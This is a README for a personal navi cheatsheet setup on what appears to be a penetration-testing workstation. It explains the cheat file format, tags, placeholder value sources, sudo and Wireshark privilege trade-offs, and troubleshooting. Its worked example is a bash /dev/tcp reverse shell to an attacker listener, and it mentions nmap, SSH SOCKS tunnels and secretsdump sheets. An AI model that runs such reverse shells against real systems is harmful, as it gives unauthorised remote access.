# navi — searchable, runnable cheatsheets

navi turns a plain-text list of commands into a **fuzzy-searchable picker that
prompts you for the arguments and runs (or inserts) the command**. It's the
"do the thing" layer over `ops` (which is just the static list of your shell
functions).

- **`ops`** = glanceable list of *your zsh functions* (`vpnip`, `serve`, `mark`…).
- **navi** = search a cheatsheet of *runnable one-liners* (reverse shells, nmap,
  SSH tunnels, impacket…) and fill in the `<args>`.

They don't overlap: functions live in `~/.zshrc`, runnable one-liners live in the
cheat file. Keep each in its own place — don't duplicate.

---

## Using it

| How | What happens | Inserts / runs | In history? |
|---|---|---|---|
| **`Ctrl-G`** (anywhere on the prompt) | picker over **all sheets** → resolves `<args>` | **inserts** on your line, editable | ✅ |
| **`cheats`** | **pick a sheet first** (via fzf), then browse just that one | **inserts** (`print -z`) | ✅ |
| **`cheats pivot`** | open one sheet directly by name | **inserts** | ✅ |
| `ops <term>` | all-sheets picker, pre-filtered to `<term>` | **inserts** | ✅ |
| `navi` | picker over all sheets | **runs immediately** | ❌ |
| `navi --query "<term>"` | open pre-filtered | **runs immediately** | ❌ |
| `navi --tag-rules <tag>` | restrict the picker to one tag (what `cheats` uses) | runs / `--print` to insert | depends |
| `navi --print` | resolve + print the command instead of running it | print to stdout | — |

**Why some land in history and some don't.** navi has two final actions:
*execute* (it runs the command in its own child shell — never touches your zsh
line editor, so **nothing is recorded** except the `navi`/`cheats` you typed) and
*print* (it writes the resolved command to stdout). `Ctrl-G`, `cheats`, and
`ops <term>` all use **print + `print -z`** to drop the command onto your prompt —
editable, and recorded in shell history when you hit Enter. Only bare `navi` /
`navi --query` execute directly, so those leave no history.

**Choosing between sheets.** `Ctrl-G` searches everything at once — fastest when
you know the command's name. `cheats` is for when you want to *browse one topic*:
it lists your sheet files, you pick one, and navi opens filtered to just that
sheet (via `--tag-rules`, since each file's tag equals its filename). You can also
just type a tag (`pivot`, `ad`, `recon`…) into the normal `Ctrl-G` picker to
narrow it inline.

**Recommendation: use `Ctrl-G` or `cheats`.** They put the finished command on
your prompt so you can *see the arguments before running it* — and it lands in
history for re-use. Bare `navi` executes right away with no history — easy to fire
a half-filled command by accident.

### The flow

1. `Ctrl-G` → start typing (e.g. `revs`, `nmap`, `ssh local`).
2. Pick the entry with ↑/↓ + Enter.
3. navi asks for each `<placeholder>` — pick from a list or type a value.
4. The full command lands on your prompt. Review, Enter to run.

---

## Where the cheats live

The whole `navi/` directory is symlinked and **every `*.cheat` in it is loaded** —
they all merge into the same `Ctrl-G` picker. Cheats are split one-file-per-topic:

```
projects/terminal/navi/   →  ~/.config/terminal/navi/   (symlink, whole dir)
├── core.cheat    % shells, core    reverse shells, listener, TTY, HTTP server, transfers
├── recon.cheat   % recon, web      nmap, ffuf, gobuster
├── ad.cheat      % ad, windows     smbclient, secretsdump, psexec
├── pivot.cheat   % pivot, tunnel   ssh -L / -D / -R
└── utils.cheat   % utils           base64, linpeas
```

`~/.zshrc` points navi at that directory:

```bash
export NAVI_PATH="$HOME/.config/terminal/navi:$HOME/.local/share/navi/cheats"
```

Any `*.cheat` file in those dirs is picked up (recursively — subdirs work too).
Edit a file, save, and the next `Ctrl-G` sees the change — **no reload needed**.

**Filter to one topic** by typing its `%` tag in the picker — e.g. type `pivot`
to see only the SSH-forward cheats, `ad` for the Windows/AD set.

> ⚠️ **`$ var:` sources are per-`%`-block, not global.** A `$ lhost:` source only
> feeds `<lhost>` placeholders in the **same `%` tag block** — it does not reach
> another file, nor another `%` block in the same file. Each block that uses a
> placeholder needs its own copy of that source. (That's why `core.cheat` and
> `utils.cheat` both carry `$ lhost:`/`$ lport:`, and why the two-block discovery
> sheets repeat `$ iface:` / `$ cidr:` in each block.) See **Sections within a
> sheet** below for the proof.

---

## Cheat file format

A `.cheat` file is three kinds of line:

```
% tag1, tag2                         ← tags for the whole file (searchable)

# Human description (THIS is what you search for)
the command --flag <variable>        ← the runnable command, <vars> become prompts

$ variable: <shell command>          ← optional: supplies a value list for <variable>
```

### Example, dissected

```
% shells, core

# Reverse shell — bash /dev/tcp
bash -i >& /dev/tcp/<lhost>/<lport> 0>&1

$ lhost: ip -4 -o addr show tun0 | awk '{print $4}' | cut -d/ -f1
$ lport: printf '4444\n443\n9001\n'
```

- The `#` line is the title you fuzzy-search ("reverse shell bash").
- `<lhost>` / `<lport>` are **placeholders** → navi prompts for each.
- `$ lhost:` runs a command and offers its output as a **suggestion list**
  (here: your live `tun0` IP). `$ lport:` offers a few common ports.
- A placeholder with **no `$ var:` line** → navi shows a **free-text input** so
  you type the value (this is how `<rhost>`, `<user>`, `<password>` work here).

---

## Configuring existing commands

Open the relevant topic file (`recon.cheat`, `core.cheat`, …). Common tweaks:

**Change what a command does** — edit the command line under its `#` title
(e.g. in `recon.cheat`):
```
# nmap — quick top-1000 with versions + default scripts
nmap -sC -sV -T4 -Pn <rhost> -oN nmap_<rhost>.txt
```
e.g. add `-vv`, change `-T4`→`-T3`, change the output filename.

**Change the suggestions for an argument** — edit its `$ var:` line:
```
$ lport: printf '4444\n443\n80\n8000\n9001\n1337\n'      # add/remove ports here
$ rport: printf '80\n443\n445\n3389\n22\n8080\n'
$ wordlist: printf '%s\n' /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt /usr/share/wordlists/dirb/common.txt
```

**Make an argument a free-text prompt instead of a list** — delete its `$ var:`
line. (This is exactly why `<rhost>` has no source: so navi always *asks* for the
target instead of silently auto-filling an empty `$TARGET`.)

**Make an argument auto-fill from a command** — add a `$ var:` line. If it returns
one line, that value is offered; you can still type a different one.

> ⚠️ Gotcha: if a `$ var:` source can return **nothing** (e.g. `echo "$TARGET"`
> when `$TARGET` is unset), navi may auto-fill it with an empty value and skip the
> prompt. For "must be typed" args (target hosts), prefer **no source**.

---

## Adding new commands

Either drop a **new topic file** (`cloud.cheat`, `web.cheat`…) in the `navi/`
folder, or append a `#` title + command (+ optional `$ var:` sources) to an
existing one, under a `%` tag line:

```
% pivot, tunnel
# Spawn a SOCKS proxy through an SSH host
ssh -N -D <socksport> <user>@<sshhost>

$ socksport: printf '1080\n9050\n'
```

Save → `Ctrl-G` → search "socks". Done. Notes:

- **Title = your search text.** Make it descriptive ("ffuf vhost fuzz", not "ffuf").
- **Reuse variable names *within a `%` block*.** `<lhost>` reuses the `$ lhost:`
  source defined in its own block. Across blocks or files the source doesn't
  carry — repeat the `$ var:` line in each block that uses it.
- **Group with tags.** The `%` line at the top tags the whole file; type a tag in
  the picker to filter to it. One topic per file keeps tags clean.
- **New files = new topics.** Every `*.cheat` under `navi/` (and `$NAVI_PATH`) is
  loaded automatically, including subdirectories — no wiring needed.

### Creating a whole new sheet

Copy the template and edit it — that's the entire process:

```bash
cd ~/.config/terminal/navi          # (symlinked to the repo's navi/ dir)
cp TEMPLATE.cheat.example cloud.cheat
$EDITOR cloud.cheat                  # set "% cloud, ..." + your commands
```

`Ctrl-G` and `cheats cloud` pick it up immediately. **No symlink, no script
edits** — the whole `navi/` dir is one symlink, `cheats` globs `*.cheat` at
runtime, and the dir is already on `$NAVI_PATH`. Two rules only:

1. **Put the filename in the `%` tag line** (`cloud.cheat` → `% cloud, …`) so
   `cheats cloud` filters to it (`navi --tag-rules cloud`).
2. **`$ var:` sources are per-`%`-block** — repeat any shared source (`$ lhost:`, …)
   in each block (and each file) that uses the placeholder.

> `TEMPLATE.cheat.example` keeps the `.example` suffix on purpose: navi only loads
> `*.cheat`, so the template never shows up in your picker until you copy it.

### Sections within a sheet

Three ways to organise *inside* one file, weakest to strongest:

1. **Visual divider** — a `# ── Section ──` comment line. It's only a *title* when
   a command follows it directly; followed by another `#` or a `$ var:` line it's
   **discarded** (no picker entry). Pure decoration for readability.
2. **Tagged sub-section** — a second `%` line mid-file. **Tags apply from each `%`
   line down to the next one**, so you can split a sheet into filterable groups:
   ```
   % host-discovery-passive, passive, capture
   # tcpdump — passive capture to pcap
   sudo tcpdump -i <iface> -nn -w out.pcap

   % host-discovery-passive, passive, process     ← new tag context starts here
   # tshark — extract hosts from a pcap
   tshark -r <pcap> -T fields -e ip.src | sort -u
   ```
   Now `navi --tag-rules capture` (or typing `capture` in `Ctrl-G`) shows only the
   first group, `process` only the second. Keep the **filename tag in every block**
   so `cheats <file>` still shows the whole sheet.
3. **Separate file** — a whole new `<topic>.cheat` (see above). Biggest unit; the
   only one that appears in the `cheats` file-picker.

> ⚠️ **`$ var:` sources are scoped to their own `%` block — they do NOT carry
> across blocks.** A `$ iface:` sitting under the `process` block will *not* fill
> an `<iface>` used in the `capture` block; that placeholder shows an **empty
> picker** (this exact bug hit the Wireshark cheat). **Put a copy of each source
> in every block that uses it.** Verified behaviour:
> ```
> % t, blocka
> echo A-<v>            →  navi --tag-rules blocka  ⇒  "echo A-"        (empty: no source here)
> % t, blockb
> echo B-<v>
> $ v: printf 'X\n'     →  navi --tag-rules blockb  ⇒  "echo B-X"       (source in-block: works)
> ```
> See `host-discovery-passive.cheat` / `host-discovery-active.cheat` — each block
> repeats the `$ iface:` / `$ cidr:` it needs.

### Value-source tricks

A `$ var:` line is just a shell command — its **stdout, one entry per line**,
becomes the suggestion list. It **runs live every time the picker opens**, so the
list is never stale: bring `tun0` up and it appears next invocation; tear it down
and it's gone. Build the list with normal shell plumbing (`awk`, `sed`, `grep`):

```
# Real example — pick a live network interface (from host-discovery-passive.cheat)
sudo tcpdump -i <iface> -nn
$ iface: ip -o link show | awk -F': ' '{print $2}' | sed 's/@.*//' | grep -v '^lo$'
#         └ list ifaces ┘ └ take the name ┘ └ strip veth@ifN ┘ └ drop loopback ┘

# Find files relative to where you invoke the cheat
tshark -r <pcap>
$ pcap: find . -maxdepth 2 -name '*.pcap*' 2>/dev/null   # path-relative: cd to the dir first

# Pick a file interactively, column-style
cat <file>
$ file: ls --- --column 1                # show a column; navi/fzf picks

# Multi-select (space-separated result)
kill <pids>
$ pids: ps -e --no-headers --- --multi   # --multi lets you select several
```
Flags after `---` are passed to the picker: `--multi`, `--column N`,
`--delimiter`, `--header`, etc. See `navi --help` and the
[navi cheatsheet syntax](https://github.com/denisidoro/navi/blob/master/docs/cheatsheet_syntax.md).

---

## `sudo` in cheats

`sudo` is fine anywhere — navi runs the command in your real terminal, so the
password prompt appears normally (both `Ctrl-G` and bare `navi`). Add it to any
command needing root (`nmap -sS`, `tcpdump`, `arp-scan`, …). For GUI tools, use
`sudo -E` to preserve `DISPLAY`/`XAUTHORITY` so the window can open.

**Wireshark + root — a known tradeoff.** Wireshark's dissectors parse
attacker-controlled bytes off the wire and have a long CVE history; a crafted
packet that trips one runs as whatever Wireshark runs as. Run as root (the cheat
default, `sudo -E`) and a dissector bug is root RCE from a passive sniff; the
upside is it just works. On a throwaway, reimaged attack VM with a current
Wireshark that's a thin, well-patched surface — a defensible call, and what the
`host-discovery-passive.cheat` entry does.

If you'd rather shrink the blast radius to your user account, capture
unprivileged instead and drop the `sudo`:

```bash
sudo dpkg-reconfigure wireshark-common   # answer "Yes" → non-root capture
sudo usermod -aG wireshark $USER          # log out/in afterwards
wireshark                                 # runs as you, captures fine
```

---

## More cheatsheets (community)

```bash
navi repo browse        # fetch community cheatsheets interactively
navi repo add <user>/<repo>
navi info cheats-path   # where navi keeps fetched repos
```

Those land in `~/.local/share/navi/cheats` (already on your `$NAVI_PATH`), so
they show up in the same `Ctrl-G` picker alongside your topic cheats.

---

## Troubleshooting

| Symptom | Fix |
|---|---|
| Command ran with a blank argument | a `$ var:` source returned empty → remove the source (free-text prompt) or guard it |
| `Ctrl-G` does nothing | `navi` not installed, or the widget line missing — check `command -v navi` and the `navi widget zsh` line in `~/.zshrc`; open a new shell |
| New cheat doesn't show | wrong dir — it must be under a `$NAVI_PATH` entry; `echo $NAVI_PATH` |
| Want it on the line, not executed | use `Ctrl-G`, `cheats`, or `ops <term>` (all insert), not bare `navi` (runs) |
| Picked command missing from history | you used bare `navi`/`navi --query` (executes in a child shell). Use `Ctrl-G`/`cheats`/`ops <term>` — they insert via `print -z` and record on Enter |
| Tun0 suggestion empty | VPN down — `<lhost>` falls back to a typed value; bring up the tunnel for auto-fill |

---

## Cheatsheet at a glance

```
% tag                         file-wide tags
# description                 searchable title  (one per command)
command <var>                 the command; <var> → prompt
$ var: shell-command          suggestions for <var>  (omit → free text)
$ var: cmd --- --multi        picker flags after ---
```
